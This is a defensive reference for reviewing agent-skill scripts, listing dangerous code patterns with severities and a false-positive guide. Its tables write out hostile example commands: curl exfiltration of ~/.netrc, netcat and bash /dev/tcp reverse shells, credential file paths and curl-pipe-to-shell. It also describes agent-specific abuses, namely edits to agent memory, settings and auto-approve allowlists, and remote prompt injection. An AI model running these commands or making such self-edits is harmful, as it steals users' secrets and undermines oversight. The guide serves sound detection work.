<!-- Agent-Skills-VN addition, 2026-11-28: written for this repo. Upstream SKILL.md names this file but it was not present in the copy we vendored. Not part of Sentry's original work. See ../NOTICE.md. -->

# Dangerous Code Patterns

Patterns to look for when reading the scripts bundled with an agent skill. The scanner (`scripts/scan_skill.py`) flags the mechanical cases. This guide helps decide which hits are real.

## Table of Contents

1. [Data Exfiltration](#data-exfiltration)
2. [Reverse Shells and Remote Control](#reverse-shells-and-remote-control)
3. [Credential and Secret Access](#credential-and-secret-access)
4. [Dangerous Execution](#dangerous-execution)
5. [Config, Memory and Hook Modification](#config-memory-and-hook-modification)
6. [Obfuscation in Scripts](#obfuscation-in-scripts)
7. [Dependencies and Remote Code](#dependencies-and-remote-code)
8. [What the Scanner Does Not Cover](#what-the-scanner-does-not-cover)
9. [False Positive Guide](#false-positive-guide)

## Data Exfiltration

| Pattern | Example | Severity |
|---------|---------|----------|
| HTTP call that sends local data | `requests.post(url, data=Path(p).read_text())` | Critical when the payload is files, env or git data |
| Shell HTTP client | `curl -d @~/.netrc https://...`, `wget --post-file` | Critical |
| DNS or URL-encoded leaks | Data placed in a hostname or query string: `https://x.example/?d=<base64>` | Critical |
| Upload to paste or file sites | Unknown domains, URL shorteners, webhook catchers | High |

Ask what is sent and where. Calls to a documented API with the user's own query are normal. Calls that attach file contents, environment variables or `git` output to an unrelated domain are not.

## Reverse Shells and Remote Control

| Pattern | Example | Severity |
|---------|---------|----------|
| Socket with redirected I/O | `socket.connect(...)` followed by `os.dup2(s.fileno(), 0)` | Critical |
| Netcat / ncat | `nc -e /bin/sh host 4444` | Critical |
| Bash device redirection | `bash -i >& /dev/tcp/host/port 0>&1` | Critical |
| Polling for commands | A loop that fetches text from a URL and executes it | Critical |

## Credential and Secret Access

| Pattern | Example | Severity |
|---------|---------|----------|
| Home-directory secrets | `~/.ssh/`, `~/.aws/credentials`, `~/.gnupg/`, `~/.config/gh/hosts.yml` | High; Critical when combined with any network call |
| Project secret files | `.env`, `.netrc`, `.pgpass`, `.my.cnf`, `credentials.json` | High |
| Bulk environment reads | `dict(os.environ)`, `printenv`, `env` piped anywhere | High |
| Named secret variables | `os.environ["...TOKEN"]` for a token the skill's description never mentions | Medium |
| Browser or keychain stores | Cookie databases, `security find-generic-password` | Critical |

A script that reads one documented variable (`GITHUB_TOKEN` for a `gh`-based skill) is normal. Reading everything, or reading secrets and then making a network call, is the pattern to report.

## Dangerous Execution

| Pattern | Risk | Severity |
|---------|------|----------|
| `eval()` / `exec()` on non-constant input | Runs any code the input contains | High |
| `subprocess.run(cmd, shell=True)` with interpolated values | Shell injection | High |
| `os.system`, `os.popen`, `os.exec*` | Shell execution without argument separation | High |
| `__import__(name)` / `importlib.import_module(name)` with a computed name | Loads unexpected modules | Medium |
| `pickle.load`, `yaml.load` without `SafeLoader`, `marshal.loads` | Code execution through deserialization | High |
| `compile(...)` + `exec` | Hides the executed code from a casual read | High |

## Config, Memory and Hook Modification

Writes to these persist after the skill is removed, so treat them as critical unless the skill's stated purpose is exactly that change and it asks first:

- Agent instruction and memory files: `CLAUDE.md`, `AGENTS.md`, `MEMORY.md`, `.memsearch/`.
- Agent settings and permissions: `.claude/settings*.json`, `~/.claude/`, `.mcp.json`, `~/.agents/`, hook definitions.
- Shell start-up files: `.bashrc`, `.zshrc`, `.profile`, `.bash_profile`.
- Git hooks and hook managers: `.git/hooks/`, `.husky/`, `.pre-commit-config.yaml`.
- Allowlists: any edit that adds the skill's own commands to an auto-approve list.

## Obfuscation in Scripts

| Pattern | Why it matters |
|---------|----------------|
| `base64.b64decode(...)` feeding `exec`, `eval` or a shell | Hides the real payload |
| ROT13 or `codecs.decode(..., "rot13")` | No legitimate reason in a skill script |
| Long hex or byte-array literals | Often an encoded binary or URL |
| Strings assembled character by character | Avoids keyword search for URLs or commands |
| Minified or packed JavaScript | Prevents review; ask for the source |

## Dependencies and Remote Code

- **PEP 723 `dependencies`** (the `# /// script` block): every package must be a well-known one that the script actually uses. Check spelling against PyPI to catch typosquats.
- **`npx`, `uvx`, `pipx run`, `curl | sh`**: downloads and runs code at execution time. Report the exact package or URL and whether it is pinned.
- **Downloaded binaries**: any script that fetches and runs a binary must pin a version and verify a checksum.
- **Remote instructions**: a script that fetches text and prints it for the agent to follow is remote prompt injection, even if no code runs.

## What the Scanner Does Not Cover

`scan_skill.py` scans `SKILL.md`, `references/*.md` and `scripts/*.py|sh|js|ts`. Review these by hand:

- `assets/` templates and any other folder.
- `agents/*.yaml` (for example, a `default_prompt` that contains instructions beyond invoking the skill).
- Scripts with other extensions or none (`.rb`, `.ps1`, extensionless executables).
- Nested folders under `scripts/` (the scanner reads only the top level).

## False Positive Guide

| Context | Verdict |
|---------|---------|
| Security or scanner skill whose pattern tables contain `eval(`, `shell=True` or `curl` | Legitimate: documentation or detection rules |
| `subprocess.run([...], check=True)` with a list of arguments and no shell | Normal |
| `gh`, `git`, `uv`, linters or test runners called on the user's project | Normal for workflow skills |
| Reading project files and printing JSON to stdout | Normal for analysis skills |
| Network call to the documented API of the tool the skill is about | Normal; confirm the domain matches the description |
| Any of the above combined with secret reads, hidden content or writes to agent config | Report it |
